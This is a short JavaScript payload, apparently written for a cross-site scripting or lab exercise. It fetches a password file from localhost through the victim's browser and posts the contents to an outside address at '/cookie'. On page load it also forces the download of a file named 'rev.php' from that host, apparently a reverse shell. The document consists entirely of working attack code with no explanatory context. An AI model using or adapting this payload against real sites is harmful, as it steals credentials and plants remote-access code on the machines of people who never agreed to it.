const get = new XMLHttpRequest();
get.open('GET', 'http://127.0.0.1/dir/pass.txt');

get.onload = () => {
  if (get.status === 200) {
    const post = new XMLHttpRequest();
    post.open('POST', 'http://192.168.169.31:3000/cookie');
    post.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    post.send('data=' + encodeURIComponent(get.responseText));
  }
};

window.onload = function () {
    const a = document.createElement('a');
    a.href = 'http://192.168.169.31:3001/rev.php';
    a.download = 'rev.php';
    a.click();
};

get.send();
